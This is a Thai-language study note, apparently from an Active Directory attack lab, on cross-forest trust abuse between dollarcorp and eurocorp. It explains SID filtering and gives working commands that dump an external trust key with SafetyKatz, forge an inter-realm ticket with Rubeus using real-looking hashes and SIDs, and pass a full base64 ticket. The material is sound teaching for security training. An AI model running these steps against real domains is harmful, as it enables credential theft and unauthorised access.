# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/EUROCORP.LOCAL /rc4:8dcfee918b47ef114e831d49b53b7704 /domain:eurocorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/eurocorp.local /domain:eurocorp.local /rc4:8dcfee918b47ef114e831d49b53b7704 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:163373571e6c3e09673010fd60accdf0 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
/sids → SID ของ eurocorp ที่ Trust อนุญาต
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**

```powershell
Rubeus.exe asktgs /service:http/mcorp-dc.MONEYCORP.LOCAL /dc:mcorp-dc.MONEYCORP.LOCAL /ptt /ticket:<FORGED TICKET ที่ได้จากขั้นที่ 2>
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket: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
```

→ เข้าถึง SharedwithDCorp Share บน eurocorp ได้ครับ!

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?